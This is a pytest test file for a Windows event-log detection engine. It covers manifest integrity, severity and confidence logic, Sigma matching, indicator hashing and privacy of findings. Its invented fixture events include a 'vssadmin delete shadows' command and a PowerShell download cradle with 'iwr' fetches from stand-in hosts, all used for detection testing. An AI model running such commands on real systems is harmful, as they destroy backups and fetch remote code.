"""The host.windows engine: manifest, grouping, severity, confidence, indicators, privacy (design §6, §8.6-8.7).

Events are invented and Sigma rules are invented test rules; the committed shipped manifest is read
as it is. Sockets are blocked for every test.
"""
import json
import shutil
from datetime import datetime, timezone
from pathlib import Path

import pytest

from app.core.indicators import sha256_hex
from app.engines.host import engine as he
from app.engines.host.detections import NATIVE_RULES
from app.engines.host.engine import HostEngineError, HostWindowsEngine, Shipped, load_engine, load_sigma, verify_manifest
from app.engines.host.pseudonyms import Pseudonymizer, parse_local_nets
from app.engines.host.reader import FileSummary, ReadResult
from app.engines.registry import EngineRegistry, Observation
from app.services.agent_privacy import check_finding
from malware_fixtures import block_network
from test_host_sigma import OFFICE_CHILD, PS, REMAP, SCRIPT_BLOCK, SYSMON, rec, rule_file

ROOT = Path(__file__).resolve().parents[2]
PSEUDO = Pseudonymizer(bytes(range(32)))
RDP = 'Microsoft-Windows-TerminalServices-RemoteConnectionManager/Operational'
OUTSIDE, OUTSIDE_2 = '203.0.113.9', '198.51.100.7'
WORD, POWERSHELL_EXE = 'C:\\marker-path\\WINWORD.EXE', 'C:\\marker-path\\powershell.exe'
TASK_RULE = dict(logsource={'product': 'windows', 'service': 'security'}, tags=('attack.t1053.005',), level='high',
                 detection="""
sel:
  EventID: 4698
  TaskName|contains: 'invented-bad'
condition: sel
""")


@pytest.fixture(autouse=True)
def no_network(monkeypatch):
    block_network(monkeypatch)


def path_for(n, kind):
    return {'process': f'rules/windows/process_creation/r{n}.yml', 'script': f'rules/windows/powershell/powershell_script/r{n}.yml',
            'security': f'rules/windows/builtin/security/r{n}.yml'}[kind]


def sigma_id(n):
    return f'sigma:00000000-0000-4000-8000-{n:012d}'


def build(sigma=(), native=None, validation='samples'):
    """An engine with chosen native rules (validated on samples unless told otherwise) and invented Sigma rules."""
    files = [rule_file(n, path=path_for(n, kind), **spec) for n, kind, spec in sigma]
    entries = {sigma_id(n): {'level': spec.get('level', 'high'), 'validation': 'samples', 'path': f.path,
                             'file_sha256': f.sha256} for (n, _, spec), f in zip(sigma, files)}
    shipped = Shipped('ab' * 32, native or {rule: validation for rule in he.KINDS}, entries)
    return HostWindowsEngine(shipped, sigma=load_sigma(shipped, files, REMAP, 'r-invented') if entries else None)


def process(engine, records, local_nets=()):
    result = ReadResult(records=records, files=[FileSummary('cd' * 32, 1, len(records))])
    for r in records:
        result.counts[(r['Channel'], r['EventID'])] += 1
    return engine.process(Observation(he.OBSERVATION_KIND, 'host_imports:1', datetime.now(timezone.utc),
                                      {'read': result, 'pseudonymizer': PSEUDO, 'local_nets': local_nets}))


def findings(engine, records, **kwargs):
    out = process(engine, records, **kwargs).findings
    for finding in out:
        check_finding(finding)       # every Finding passes the LAN agent's evidence allowlist as it is
    return out


def one(items, kind):
    (found,) = [f for f in items if f.kind == kind]
    return found


def spray(start=0, address=OUTSIDE, first_id=100):
    return [rec(4625, 'Security', first_id + i, start + i, TargetUserName=f'marker-user-{i}',
                TargetDomainName='INVENTED-PC', IpAddress=address) for i in range(10)]


def rdp(n, at, address=OUTSIDE):
    return rec(4624, 'Security', n, at, LogonType='10', IpAddress=address, TargetUserName='marker-user',
               TargetDomainName='INVENTED-PC')


def admin(n, at=0, **extra):
    return rec(4732, 'Security', n, at, TargetSid='S-1-5-32-544', MemberSid='S-1-5-21-1-2-3-1001', **extra)


def task(n, at=0, name='\\ordinary'):
    return rec(4698, 'Security', n, at, TaskName=name)


# ---------------------------------------------------------------- manifest and loading

def test_committed_manifest_verifies_and_names_the_14_shipped_rules():
    shipped = verify_manifest()
    assert set(shipped.native) == {'H2', 'H4', 'H7', 'H8', 'H9', 'H11'} == set(he.KINDS)
    assert len(shipped.sigma) == 8
    assert {r for r, v in shipped.native.items() if v == 'unvalidated_on_samples'} == {'H2', 'H9', 'H11'}
    assert set.union(*map(set, he.SAME_TEST)) <= set(shipped.native) | set(shipped.sigma)


@pytest.fixture
def copied(tmp_path):
    source = he.SHIPPED.parents[1]
    report = tmp_path / source.relative_to(ROOT)
    (report / 'step9').mkdir(parents=True)
    for name in ('selection_rule.md', 'technique_manifest.json', 'FREEZE.json', 'step9/shipped_manifest.json'):
        shutil.copyfile(source / name, report / name)
    return tmp_path, report


def refused(copied):
    root, report = copied
    with pytest.raises(HostEngineError) as error:
        verify_manifest(report / 'step9/shipped_manifest.json', root)
    return str(error.value)


def test_manifest_copy_verifies_then_each_changed_file_is_refused(copied):
    root, report = copied
    assert verify_manifest(report / 'step9/shipped_manifest.json', root) == verify_manifest()
    original = (report / 'selection_rule.md').read_bytes()
    (report / 'selection_rule.md').write_bytes(original + b' ')
    assert refused(copied) == 'selection_rule_mismatch'
    (report / 'selection_rule.md').write_bytes(original)
    (report / 'technique_manifest.json').write_text('{}')
    assert refused(copied) == 'technique_manifest_mismatch'
    (report / 'FREEZE.json').unlink()
    assert refused(copied) == 'freeze_missing'


@pytest.mark.parametrize('change,code', [
    (lambda m: m.update(schema='other'), 'shipped_manifest_invalid'),
    (lambda m: m.update(status='nothing_ships'), 'shipped_manifest_invalid'),
    (lambda m: m.update(native_rules=[]), 'shipped_manifest_invalid'),
    (lambda m: m['native_rules'][0].update(id='H12'), 'shipped_manifest_invalid'),      # did not ship
    (lambda m: m['native_rules'].append(m['native_rules'][0]), 'shipped_manifest_invalid'),
    (lambda m: m['native_rules'][1]['constants'].update(distinct_accounts=5), 'shipped_rule_constants_mismatch'),
    (lambda m: m['native_rules'][0].update(level='low'), 'shipped_rule_constants_mismatch'),
    (lambda m: m['sigma_rules'][0].update(id='sigma:nope'), 'shipped_manifest_invalid'),
    (lambda m: m['selection_rule'].update(path='../outside.md'), 'shipped_manifest_invalid'),
    (lambda m: m['selection_rule'].update(sha256='0' * 64), 'freeze_mismatch')])
def test_a_changed_manifest_is_refused(copied, change, code):
    path = copied[1] / 'step9/shipped_manifest.json'
    manifest = json.loads(path.read_text(encoding='utf-8'))
    change(manifest)
    path.write_text(json.dumps(manifest), encoding='utf-8')
    assert refused(copied) == code


def test_without_a_manifest_the_engine_neither_registers_nor_emits(tmp_path):
    engine, registry = load_engine(tmp_path / 'absent.json', tmp_path), EngineRegistry()
    assert he.register(registry, engine) is None and registry.names() == []
    assert engine.health()['reasons'] == ['rules_missing'] and not engine.health()['available']
    with pytest.raises(HostEngineError, match='engine_unavailable'):
        process(engine, [task(1)])


def test_native_rules_still_run_when_sigma_is_unavailable(monkeypatch):
    def missing():
        raise FileNotFoundError('sigma_rules_missing')
    monkeypatch.setattr(he.sigma_harness, 'load_release', missing)
    engine, registry = load_engine(), EngineRegistry()
    health = engine.health()
    assert he.register(registry, engine) is engine
    assert (health['available'], health['reasons'], health['sigma_detail']) == (
        True, ['sigma_backend_unavailable'], 'sigma_rules_missing')
    assert health['running_rules'] == 6 and len(health['shipped_rules']) == 14 and '+sigma:none+' in engine.version
    outcome = process(engine, [admin(1)])
    assert [f.kind for f in outcome.findings] == ['new_local_admin']
    states = [s for r, s in outcome.coverage['detections'].items() if r.startswith('sigma:')]
    assert states == ['not_visible'] * 8


def test_a_sigma_file_that_differs_from_the_measured_one_disables_sigma():
    rule = rule_file(1, path=path_for(1, 'security'), **TASK_RULE)
    entry = {'level': 'high', 'validation': 'samples', 'path': rule.path, 'file_sha256': '0' * 64}
    for files in ([rule], []):
        with pytest.raises(HostEngineError, match='shipped_sigma_rule_mismatch'):
            load_sigma(Shipped('ab' * 32, {'H7': 'samples'}, {sigma_id(1): entry}), files, REMAP, 'r')
    entry['file_sha256'], entry['level'] = rule.sha256, 'medium'      # the measured level is part of the match
    with pytest.raises(HostEngineError, match='shipped_sigma_rule_mismatch'):
        load_sigma(Shipped('ab' * 32, {'H7': 'samples'}, {sigma_id(1): entry}), [rule], REMAP, 'r')


def test_unshipped_native_rules_never_emit():
    records = [rec(4720, 'Security', 1, TargetUserName='x'), rec(7045, 'System', 2) | {'Provider': 'Service Control Manager'},
               rec(1, SYSMON, 3, Image='C:\\vssadmin.exe', ParentImage='C:\\a.exe', CommandLine='vssadmin delete shadows')]
    from app.engines.host.detections import run_native
    assert {a.detection for a in run_native(records, PSEUDO)} == {'H3', 'H6', 'H12'}
    outcome = process(build(), records)
    assert outcome.findings == []
    assert {r for r, s in outcome.coverage['detections'].items() if s == 'inactive'} == \
        {'H5'} | {r.id for r in NATIVE_RULES} - set(he.KINDS)


# ---------------------------------------------------------------- one Finding per rule

def test_each_native_rule_gives_its_kind_reason_severity_and_technique():
    records = spray(address=OUTSIDE_2) + [
        admin(1), task(2), rec(1102, 'Security', 3), rec(4719, 'Security', 4, AuditPolicyChanges='%%8448'),
        rdp(5, 60), rec(1, SYSMON, 6, Image=POWERSHELL_EXE, ParentImage=WORD)]
    out = {f.kind: f for f in findings(build(), records)}
    table = {k: (f.severity, f.evidence.reasons, sorted(a.technique_id for a in f.attack)) for k, f in out.items()}
    assert table == {
        'password_spraying': ('high', ['password_spraying'], ['T1110.003']),
        'new_local_admin': ('high', ['local_admin_added'], ['T1098.007']),
        'new_scheduled_task': ('low', ['scheduled_task_created'], ['T1053.005']),
        'audit_log_tampering': ('high', ['audit_log_cleared', 'audit_policy_disabled'], ['T1685.001', 'T1685.005']),
        'outside_rdp_logon': ('medium', ['rdp_logon_from_outside'], ['T1021.001', 'T1133']),
        'office_spawned_shell': ('high', ['office_child_shell'], ['T1059.001', 'T1204.002'])}
    assert set().union(*(f.evidence.reasons for f in out.values())) | {he.SIGMA_REASON} == he.REASON_CODES
    details = out['outside_rdp_logon'].evidence.details
    assert (details['logon_type'], details['source_locality']) == (10, 'outside')
    office = out['office_spawned_shell'].evidence.details
    assert (office['parent'], office['child']) == ('winword.exe', 'powershell.exe')
    assert out['password_spraying'].evidence.details['event_counts'] == {'Security:4625': 10}


def test_grouping_is_per_host_account_and_hour_and_repeated_logs_count_once():
    engine = build()
    same_hour = findings(engine, [task(1), task(2, 3599)])
    assert [f.evidence.details['record_ids'] for f in same_hour] == [[1, 2]]
    assert len(findings(engine, [task(1), task(2, 3600)])) == 2
    assert len(findings(engine, [task(1), {**task(2), 'Computer': 'OTHER-PC'}])) == 2
    assert len(findings(engine, [admin(1), {**admin(2), 'MemberSid': 'S-1-5-21-1-2-3-1002'}])) == 2
    outcome = process(engine, [task(1), task(1)])                    # the same export given twice
    assert outcome.alerts == 1 and outcome.findings[0].evidence.details['event_counts'] == {'Security:4698': 1}


def test_record_ids_are_capped_at_20():
    (finding,) = findings(build(), [task(i, i) for i in range(1, 31)])
    assert finding.evidence.details['record_ids'] == list(range(1, 21))
    assert finding.evidence.details['event_counts'] == {'Security:4698': 30}


# ---------------------------------------------------------------- severity and confidence

@pytest.mark.parametrize('records,expected', [
    (spray() + [rdp(1, 60)], 'high'),                                  # spray, then a logon from the same address
    (spray(address=OUTSIDE_2) + [rdp(1, 60)], 'medium'),               # another address
    ([rdp(1, 0)] + spray(start=60), 'medium'),                         # the logon came first
    ([{**r, 'Computer': 'OTHER-PC'} for r in spray()] + [rdp(1, 60)], 'medium')])
def test_h9_is_high_only_after_h2_from_the_same_source_on_the_same_host(records, expected):
    assert one(findings(build(), records), 'outside_rdp_logon').severity == expected


def test_h9_does_not_rise_after_the_unshipped_failed_logon_flood():
    flood = [rec(4625, 'Security', i, i, TargetUserName='marker-user', TargetDomainName='INVENTED-PC', IpAddress=OUTSIDE)
             for i in range(100, 125)]
    assert one(findings(build(), flood + [rdp(1, 60)]), 'outside_rdp_logon').severity == 'medium'


def test_h7_takes_the_level_of_a_sigma_rule_on_the_same_event_only():
    engine = build([(1, 'security', TASK_RULE)])
    out = findings(engine, [task(1, 0, '\\invented-bad')])
    assert (one(out, 'new_scheduled_task').severity, one(out, 'sigma_rule_match').severity) == ('high', 'high')
    assert {f.confidence for f in out} == {'corroborated'}
    later = findings(engine, [task(1), task(2, 3600, '\\invented-bad')])
    assert [f.severity for f in later if f.kind == 'new_scheduled_task'] == ['low', 'high']


def test_confidence_needs_an_independent_rule_on_the_same_host_and_hour():
    def levels(records, engine=None):
        return {f.kind: f.confidence for f in findings(engine or build(), records)}
    assert levels([admin(1)]) == {'new_local_admin': 'single_signal'}
    assert set(levels([admin(1), task(2, 60)]).values()) == {'corroborated'}
    assert set(levels([admin(1), task(2, 3600)]).values()) == {'single_signal'}
    assert set(levels([admin(1), {**task(2, 60), 'Computer': 'OTHER-PC'}]).values()) == {'single_signal'}
    capped = build(native={'H4': 'samples', 'H7': 'unvalidated_on_samples'})
    assert levels([admin(1), task(2, 60)], capped) == {'new_local_admin': 'corroborated',
                                                        'new_scheduled_task': 'single_signal'}


def test_h8_and_the_sigma_log_cleared_rule_do_not_confirm_each_other():
    sigma = next(r for r in he.SAME_TEST[0] if r != 'H8')
    groups = [he.Group(d, 'hmac:' + 'a' * 32, None, '2026-01-05T10') for d in ('H8', sigma, 'H4')]
    assert he.confidence(groups[0], groups[:2], 'samples') == he.confidence(groups[1], groups[:2], 'samples') == \
        'single_signal'
    assert he.confidence(groups[0], groups, 'samples') == 'corroborated'


# ---------------------------------------------------------------- Sigma

def test_sigma_findings_carry_author_licence_and_source():
    (finding,) = [f for f in findings(build([(1, 'process', OFFICE_CHILD)], native={'H4': 'samples'}), [
        rec(1, SYSMON, 7, ParentImage=WORD, Image='C:\\cmd.exe', Hashes='MD5=' + '2' * 32 + ',SHA256=' + '3' * 64)])]
    details = finding.evidence.details
    assert (finding.kind, details['detection'], details['rule_validation']) == ('sigma_rule_match', 'sigma', 'samples')
    assert details['sigma'] == {
        'id': sigma_id(1)[6:], 'title': 'Invented rule 1', 'author': 'ETIS tests (invented rule)', 'level': 'high',
        'path': path_for(1, 'process'), 'release': 'r-invented', 'licence': 'DRL-1.1',
        'link': f'https://github.com/SigmaHQ/sigma/blob/r-invented/{path_for(1, "process")}'}
    assert [(a.technique_id, a.basis) for a in finding.attack] == [('T1204.002', sigma_id(1))]
    assert [(i.type, i.role, i.hash_algo, i.value_hash, i.value) for i in finding.indicators] == [
        ('hash', 'executed_file', 'sha256', sha256_hex('3' * 64), None)]


def test_sigma_coverage_says_not_visible_and_no_events_seen():
    engine = build([(1, 'process', OFFICE_CHILD), (2, 'security', TASK_RULE), (3, 'script', SCRIPT_BLOCK)])
    coverage = process(engine, [admin(1)]).coverage
    states = [coverage['detections'][sigma_id(n)] for n in (1, 2, 3)]
    assert states == ['not_visible', 'partial', 'not_visible']
    seen = process(engine, [task(1), rec(4688, 'Security', 2), rec(4104, PS, 3, ScriptBlockText='x')]).coverage
    assert [seen['detections'][sigma_id(n)] for n in (1, 2, 3)] == ['visible'] * 3
    assert process(engine, [admin(1)]).coverage['detections']['H11'] == 'not_visible'


def test_program_starts_seen_only_at_boot_are_not_called_visible():
    engine = build([(1, 'process', OFFICE_CHILD), (2, 'security', TASK_RULE)])
    boot = [rec(4608, 'Security', 1, seconds=20)] + [
        rec(4688, 'Security', 2 + n, seconds=20 * n, NewProcessName=name) for n, name in enumerate(('Registry', '', 'x.exe'))]
    rules = ('H11', sigma_id(1), sigma_id(2))

    def seen(records):
        coverage = process(engine, records).coverage
        return [coverage['detections'][r] for r in rules], [coverage['reasons'].get(r) for r in rules]

    assert seen([*boot, task(9)]) == (['partial', 'partial', 'visible'], ['startup_events_only'] * 2 + [None])
    later = rec(4688, 'Security', 10, seconds=3600, NewProcessName='C:\\Apps\\invented.exe')
    sysmon = rec(1, SYSMON, 11, seconds=20, Image='C:\\Windows\\System32\\smss.exe')
    other_pc = {**rec(4688, 'Security', 12, seconds=20), 'Computer': 'OTHER-PC'}
    for ordinary in (later, sysmon, other_pc):
        assert seen([*boot, ordinary, task(9)]) == (['visible'] * 3, [None] * 3)
    assert seen([*boot[1:], task(9)])[0] == ['visible'] * 3      # no recorded startup to judge by


# ---------------------------------------------------------------- indicators and privacy

def test_script_links_become_hashed_download_indicators_and_nothing_else_does():
    text = ('invented-cradle (New-Object System.Net.WebClient).DownloadString("https://files.example.com/a.ps1"); '
            'iwr http://192.168.1.5/x; iwr http://203.0.113.80/y; iwr http://share.invented-corp.example/z; '
            'iwr http://nas.local/q')
    (finding,) = findings(build([(3, 'script', SCRIPT_BLOCK)]), [
        rec(4104, PS, 1, ScriptBlockText=text) | {'Computer': 'pc1.invented-corp.example'}])
    refs = {(i.role, i.value_hash) for i in finding.indicators}
    assert refs == {('download_url', sha256_hex('https://files.example.com/a.ps1')),
                    ('download_host', sha256_hex('files.example.com')),
                    ('download_url', sha256_hex('http://203.0.113.80/y'))}
    host = next(i for i in finding.indicators if i.role == 'download_host')
    assert host.registered_domain_hash == sha256_hex('example.com')


def test_only_outside_addresses_become_indicators():
    out = findings(build(), spray(address='10.1.2.3'))
    assert out[0].indicators == [] and out[0].evidence.details['source_locality'] == 'local'
    assert findings(build(), [rdp(1, 0)], local_nets=parse_local_nets(
        ['203.0.113.0/24'])) == []
    (ref,) = findings(build(), [rdp(1, 0)])[0].indicators
    assert (ref.type, ref.role, ref.value, ref.value_hash) == ('ip', 'remote_endpoint', None, sha256_hex(OUTSIDE))


def test_private_values_never_reach_a_finding():
    records = spray() + [
        rdp(1, 60) | {'WorkstationName': 'MARKER-WS'}, admin(2, MemberName='CN=marker-user'),
        task(3, name='\\marker-task', ) | {'TaskContent': 'marker-command'},
        rec(1102, 'Security', 4, SubjectUserName='marker-user'),
        rec(1, SYSMON, 5, Image=POWERSHELL_EXE, ParentImage=WORD, CommandLine='powershell marker-command',
            User='MARKER-PC\\marker-user'),
        rec(4104, PS, 6, ScriptBlockText='invented-cradle marker-script https://marker-host.example/marker-link'),
        rec(1149, RDP, 7, 60, Param1='marker-user', Param2='MARKER-PC', Param3=OUTSIDE)]
    records = [{**r, 'Computer': 'MARKER-PC'} for r in records]
    engine = build([(1, 'process', OFFICE_CHILD), (3, 'script', SCRIPT_BLOCK)])
    outcome = process(engine, records)
    text = json.dumps([f.model_dump(mode='json') for f in outcome.findings] + [outcome.coverage]).lower()
    assert len({f.kind for f in outcome.findings}) == 7
    for private in ('marker', OUTSIDE, 's-1-5-21', '.exe\\', 'c:\\'):
        assert private not in text
    assert all(f.evidence.details['host_ref'] == PSEUDO.host_ref('MARKER-PC') for f in outcome.findings)


def test_records_without_a_time_or_id_are_skipped_not_fatal():
    broken = [{**task(1), 'TimeCreated': None}, {**task(1), 'EventRecordID': None}]
    assert findings(build([(1, 'security', TASK_RULE)]), broken) == []
